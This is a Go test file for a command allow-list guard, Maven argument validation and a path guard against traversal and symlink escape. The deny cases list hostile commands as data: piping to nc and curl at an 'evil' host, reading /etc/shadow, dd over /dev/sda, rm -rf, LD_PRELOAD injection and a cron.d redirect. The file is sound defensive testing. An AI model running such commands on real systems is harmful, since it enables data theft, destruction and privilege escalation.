package security

import (
	"os"
	"path/filepath"
	"testing"
)

// ---------------------------------------------------------------------------
// CommandGuard tests
// ---------------------------------------------------------------------------

func TestCommandGuard(t *testing.T) {
	g := NewCommandGuard(
		[]string{
			"docker",
			"systemctl",
			"ls",
			"tail",
			"grep",
			"bash",
			"java -jar",
			"/data/deploy_mcp/scripts/",
		},
		[]string{"rm -rf /", "mkfs", "dd if="},
	)

	allowed := []string{
		"docker ps",
		"sudo docker restart app", // sudo stripped
		"ls -l /opt/app",          //
		"ls /opt/app && tail -n 5 /var/log/app/x", // every segment validated
		"systemctl status app | grep active",
		"tail -f /var/log/app.log &",
		"FOO=bar docker ps",          // env assignment stripped
		"java -jar /opt/app/app.jar", // multi-word prefix
		"/data/deploy_mcp/scripts/deploy.sh",
		"bash /data/deploy_mcp/scripts/deploy.sh", // sh/bash running a script file
	}

	for _, cmd := range allowed {
		if err := g.Validate(cmd); err != nil {
			t.Errorf("expected ALLOW for %q, got: %v", cmd, err)
		}
	}

	blocked := []string{
		// injection via shell metacharacters after an allowed prefix
		"ls /tmp; rm -rf /data",
		"ls $(cat /etc/shadow)",
		"ls `whoami`",
		"tail /var/log/x > /etc/cron.d/evil",
		"docker ps | nc evil 4444", // nc not whitelisted
		"docker ps && curl evil.sh",
		// word boundary: ls must not match lsattr
		"lsattr /opt",
		// inline shell execution
		"bash -c 'cat /etc/shadow'",
		"sh -c 'id'",
		"sudo bash -c 'id'",
		"bash -s",
		// unknown commands
		"curl http://evil",
		"python3 -c 'import os'",
		// blocked patterns always win
		"sudo dd if=/dev/zero of=/dev/sda",
		// unbalanced quotes
		"ls '/opt",
	}

	for _, cmd := range blocked {
		if err := g.Validate(cmd); err == nil {
			t.Errorf("expected DENY for %q, got nil", cmd)
		}
	}
}

func TestCommandGuardEmptyAllowList(t *testing.T) {
	g := NewCommandGuard(nil, []string{"rm -rf /"})
	if err := g.Validate("anything goes here"); err != nil {
		t.Errorf("empty allow-list should permit non-blocked commands: %v", err)
	}
	if err := g.Validate("rm -rf /"); err == nil {
		t.Error("blocked pattern must still be denied with empty allow-list")
	}
	// dangerous syntax is still rejected even with an open allow-list
	if err := g.Validate("ls $(id)"); err == nil {
		t.Error("command substitution must be denied even with empty allow-list")
	}
}

func TestCommandGuardEmptyCommand(t *testing.T) {
	g := NewCommandGuard([]string{"ls"}, nil)
	if err := g.Validate(""); err == nil {
		t.Error("empty command must be rejected")
	}
	if err := g.Validate("   "); err == nil {
		t.Error("whitespace-only command must be rejected")
	}
}

func TestCommandGuardSudoStripping(t *testing.T) {
	g := NewCommandGuard([]string{"systemctl"}, nil)
	cases := []struct {
		cmd     string
		allowed bool
	}{
		{"sudo systemctl restart app", true},
		{"systemctl status", true},
		{"sudo nginx reload", false}, // nginx not allowed
		{"sudo rm -rf /", false},     // blocked pattern
	}
	for _, tc := range cases {
		err := g.Validate(tc.cmd)
		if tc.allowed && err != nil {
			t.Errorf("expected ALLOW for %q, got: %v", tc.cmd, err)
		}
		if !tc.allowed && err == nil {
			t.Errorf("expected DENY for %q, got nil", tc.cmd)
		}
	}
}

func TestCommandGuardEnvAssignments(t *testing.T) {
	g := NewCommandGuard([]string{"docker"}, nil)
	allowed := []string{
		"FOO=bar docker ps",
		"A=1 B=2 docker ps",
		"MY_VAR=hello docker run img",
	}
	for _, cmd := range allowed {
		if err := g.Validate(cmd); err != nil {
			t.Errorf("expected ALLOW for %q, got: %v", cmd, err)
		}
	}
}

func TestCommandGuardRejectsCodeInjectionEnvAndShells(t *testing.T) {
	g := NewCommandGuard(nil, nil)
	denied := []string{
		"LD_PRELOAD=/tmp/evil.so ls",
		"ld_preload=/tmp/evil.so ls",
		"DYLD_INSERT_LIBRARIES=/tmp/evil.dylib ls",
		"BASH_ENV=/tmp/evil.sh bash script.sh",
		"IFS=, ls",
		"/bin/sh -c id",
		"/usr/bin/bash -c id",
		"/bin/dash -c id",
		"sh -ec id",
		"sudo -u root sh -c id",
		"sudo -E env LD_PRELOAD=/tmp/x.so ls",
	}
	for _, cmd := range denied {
		if err := g.Validate(cmd); err == nil {
			t.Errorf("expected DENY for %q", cmd)
		}
	}
	// Plain sudo with a harmless command remains allowed.
	if err := g.Validate("sudo -u app systemctl restart app"); err != nil {
		t.Errorf("sudo -u app systemctl must be allowed: %v", err)
	}
}

func TestValidateMavenArgs(t *testing.T) {
	allowed := [][]string{{"clean", "package", "-DskipTests"}, {"package", "-P", "prod"}}
	for _, args := range allowed {
		if err := ValidateMavenArgs(args); err != nil {
			t.Errorf("expected ALLOW for %v: %v", args, err)
		}
	}
	denied := [][]string{
		{"-Dmaven.ext.class.path=/tmp/evil.jar", "package"},
		{"--settings=/tmp/settings.xml", "package"},
		{"-f", "/tmp/pom.xml", "package"},
		{"org.codehaus.mojo:exec-maven-plugin:exec"},
		{"exec:exec"},
	}
	for _, args := range denied {
		if err := ValidateMavenArgs(args); err == nil {
			t.Errorf("expected DENY for %v", args)
		}
	}
}

func TestSplitCommandEdgeCases(t *testing.T) {
	// unbalanced single quotes
	if _, err := splitCommand("ls '/opt"); err == nil {
		t.Error("unbalanced single quotes must be rejected")
	}
	// unbalanced double quotes
	if _, err := splitCommand(`ls "/opt`); err == nil {
		t.Error("unbalanced double quotes must be rejected")
	}
	// command substitution inside double quotes
	if _, err := splitCommand(`ls "$(id)"`); err == nil {
		t.Error("command substitution inside double quotes must be rejected")
	}
	if _, err := splitCommand("ls `id`"); err == nil {
		t.Error("backtick command substitution must be rejected")
	}
	// process substitution
	if _, err := splitCommand("diff <(sort a) <(sort b)"); err == nil {
		t.Error("process substitution <(...) must be rejected")
	}
	if _, err := splitCommand("echo hello > /tmp/x"); err == nil {
		t.Error("I/O redirection must be rejected")
	}
	if _, err := splitCommand("echo hello < /tmp/x"); err == nil {
		t.Error("I/O redirection < must be rejected")
	}
	// escaped characters
	parts, err := splitCommand(`ls /opt/app\ with\ spaces`)
	if err != nil {
		t.Fatalf("escaped spaces should be allowed: %v", err)
	}
	if len(parts) != 1 {
		t.Errorf("expected 1 part, got %d: %v", len(parts), parts)
	}
	// separators inside quotes are literal
	parts, err = splitCommand(`ls "a;b;c"`)
	if err != nil {
		t.Fatalf("quoted separator should be literal: %v", err)
	}
	if len(parts) != 1 {
		t.Errorf("expected 1 part (quoted semicolon), got %d: %v", len(parts), parts)
	}
	// empty after trim
	if _, err := splitCommand(";;;  "); err == nil {
		t.Error("all-separator command must be rejected (empty)")
	}
}

func TestIsEnvAssignment(t *testing.T) {
	cases := map[string]bool{
		"FOO=bar": true,
		"_X=y":    true,
		"A1=val":  true,
		"a=b":     true,
		"=value":  false, // empty name
		"1A=b":    false, // starts with digit
		"ls":      false, // no =
		"FOO":     false, // no =
		"A B=val": false, // space in name
	}
	for tok, want := range cases {
		got := isEnvAssignment(tok)
		if got != want {
			t.Errorf("isEnvAssignment(%q) = %v, want %v", tok, got, want)
		}
	}
}

func TestMatchPrefix(t *testing.T) {
	cases := []struct {
		cmd, prefix string
		want        bool
	}{
		{"ls", "ls", true},
		{"ls -l", "ls", true},
		{"lsattr /opt", "ls", false},                   // word boundary
		{"/opt/scripts/run.sh", "/opt/scripts/", true}, // path prefix
		{"docker ps", "docker", true},
		{"docker", "docker", true},     // exact match
		{"dockerize", "docker", false}, // word boundary
		{"", "ls", false},              // empty cmd
		{"ls", "", false},              // empty prefix
	}
	for _, tc := range cases {
		got := matchPrefix(tc.cmd, tc.prefix)
		if got != tc.want {
			t.Errorf("matchPrefix(%q, %q) = %v, want %v", tc.cmd, tc.prefix, got, tc.want)
		}
	}
}

func TestCheckShellInvocation(t *testing.T) {
	cases := []struct {
		cmd     string
		allowed bool
	}{
		{"bash /path/to/script.sh", true},
		{"sh /path/to/script.sh", true},
		{"bash -c 'echo hi'", false},
		{"sh -c 'echo hi'", false},
		{"bash -s", false},
		{"bash --", false},
		{"bash -cx script.sh", false}, // -c prefix match
		{"ls -l", true},               // not sh/bash
		{"", true},                    // empty is fine (no command)
	}
	for _, tc := range cases {
		err := checkShellInvocation(tc.cmd)
		if tc.allowed && err != nil {
			t.Errorf("expected ALLOW for %q, got: %v", tc.cmd, err)
		}
		if !tc.allowed && err == nil {
			t.Errorf("expected DENY for %q, got nil", tc.cmd)
		}
	}
}

// ---------------------------------------------------------------------------
// PathGuard tests
// ---------------------------------------------------------------------------

func TestPathGuardSymlinkEscape(t *testing.T) {
	root := t.TempDir()
	allowedDir := filepath.Join(root, "allowed")
	secretDir := filepath.Join(root, "secret")
	if err := os.MkdirAll(allowedDir, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(secretDir, 0755); err != nil {
		t.Fatal(err)
	}
	secretFile := filepath.Join(secretDir, "passwd")
	if err := os.WriteFile(secretFile, []byte("x"), 0600); err != nil {
		t.Fatal(err)
	}

	g := NewPathGuard([]string{allowedDir})

	// Direct traversal.
	if err := g.Validate(filepath.Join(allowedDir, "..", "secret", "passwd")); err == nil {
		t.Error("traversal path must be denied")
	}

	// Symlink planted inside the allowed dir pointing outside.
	link := filepath.Join(allowedDir, "escape")
	if err := os.Symlink(secretDir, link); err != nil {
		t.Fatal(err)
	}
	if err := g.Validate(filepath.Join(link, "passwd")); err == nil {
		t.Error("symlink escape must be denied")
	}

	// Legit path inside allowed dir (not yet existing) stays allowed.
	if err := g.Validate(filepath.Join(allowedDir, "new", "file.jar")); err != nil {
		t.Errorf("new file inside allowed dir must be permitted: %v", err)
	}

	// Dangling symlink inside the allowed dir must be rejected: a later write
	// could create the target outside the whitelist.
	dangling := filepath.Join(allowedDir, "dangling")
	if err := os.Symlink(filepath.Join(secretDir, "not-yet-created"), dangling); err != nil {
		t.Fatal(err)
	}
	if err := g.Validate(dangling); err == nil {
		t.Error("dangling symlink must be denied")
	}
	if err := g.Validate(filepath.Join(dangling, "child")); err == nil {
		t.Error("path through dangling symlink must be denied")
	}

	// Allowed prefix itself is a symlink to the real dir.
	linkPrefix := filepath.Join(root, "link-to-allowed")
	if err := os.Symlink(allowedDir, linkPrefix); err != nil {
		t.Fatal(err)
	}
	g2 := NewPathGuard([]string{linkPrefix})
	if err := g2.Validate(filepath.Join(allowedDir, "file.txt")); err != nil {
		t.Errorf("real path under a symlinked prefix must be permitted: %v", err)
	}
}

func TestPathGuardBasicAllow(t *testing.T) {
	root := t.TempDir()
	allowed := filepath.Join(root, "opt", "app")
	if err := os.MkdirAll(allowed, 0755); err != nil {
		t.Fatal(err)
	}
	g := NewPathGuard([]string{allowed})

	// Exact prefix match.
	if err := g.Validate(allowed); err != nil {
		t.Errorf("exact allowed path must be permitted: %v", err)
	}
	// Sub-path.
	if err := g.Validate(filepath.Join(allowed, "sub", "file.txt")); err != nil {
		t.Errorf("sub-path must be permitted: %v", err)
	}
}

func TestPathGuardPrefixBoundary(t *testing.T) {
	root := t.TempDir()
	allowed := filepath.Join(root, "opt", "app")
	sibling := filepath.Join(root, "opt", "app-evil")
	if err := os.MkdirAll(allowed, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(sibling, 0755); err != nil {
		t.Fatal(err)
	}
	g := NewPathGuard([]string{allowed})

	// /opt/app-evil must NOT match /opt/app prefix.
	if err := g.Validate(sibling); err == nil {
		t.Error("sibling directory with similar prefix must be denied")
	}
	if err := g.Validate(filepath.Join(sibling, "file.txt")); err == nil {
		t.Error("file under sibling directory must be denied")
	}
}

func TestPathGuardTraversal(t *testing.T) {
	root := t.TempDir()
	allowed := filepath.Join(root, "allowed")
	other := filepath.Join(root, "other")
	if err := os.MkdirAll(allowed, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(other, 0755); err != nil {
		t.Fatal(err)
	}
	g := NewPathGuard([]string{allowed})

	// ../ traversal from allowed to other.
	traversal := filepath.Join(allowed, "..", "other", "file")
	if err := g.Validate(traversal); err == nil {
		t.Error(".. traversal to sibling dir must be denied")
	}
}

func TestPathGuardValidateDir(t *testing.T) {
	root := t.TempDir()
	allowed := filepath.Join(root, "data")
	if err := os.MkdirAll(allowed, 0755); err != nil {
		t.Fatal(err)
	}
	g := NewPathGuard([]string{allowed})

	if err := g.ValidateDir(allowed); err != nil {
		t.Errorf("ValidateDir on allowed dir must pass: %v", err)
	}
	if err := g.ValidateDir(root); err == nil {
		t.Error("ValidateDir on parent (not allowed) must fail")
	}
}
